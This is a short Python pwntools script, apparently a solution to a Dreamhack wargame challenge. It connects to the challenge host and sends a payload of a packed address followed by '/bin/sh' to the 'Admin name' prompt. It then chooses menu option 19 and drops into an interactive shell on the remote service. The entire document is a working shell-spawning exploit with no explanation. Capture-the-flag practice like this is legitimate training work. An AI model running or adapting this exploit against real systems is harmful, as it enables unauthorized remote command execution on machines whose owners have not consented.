from pwn import *

name = 0x0804a0ac

r = remote("host3.dreamhack.games" ,18843)

payload = p32(name + 4)
payload += b"/bin/sh"

r.sendafter(b"Admin name: ", payload)
r.sendlineafter(b"What do you want?: ", b"19")
r.interactive()